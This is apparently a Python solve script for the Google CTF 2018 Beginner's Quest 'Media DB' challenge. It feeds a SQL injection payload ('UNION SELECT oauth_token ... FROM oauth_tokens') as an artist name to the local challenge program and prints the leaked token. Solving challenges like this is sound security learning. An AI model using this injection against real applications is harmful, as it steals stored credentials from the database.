# Google CTF 2018, Beginner's Quest: Media DB. run.sh starts this in a container, next to media-db.py and oauth_token.
import subprocess

artist = "x' UNION SELECT oauth_token, 1 FROM oauth_tokens --"
typed = ["1", artist, "any song", "4", "5"]             # add a song, shuffle, exit
output = subprocess.run(["python3", "media-db.py"], input="\n".join(typed) + "\n", capture_output=True, text=True).stdout
print(output.split("== new playlist ==")[1].strip().splitlines()[0])
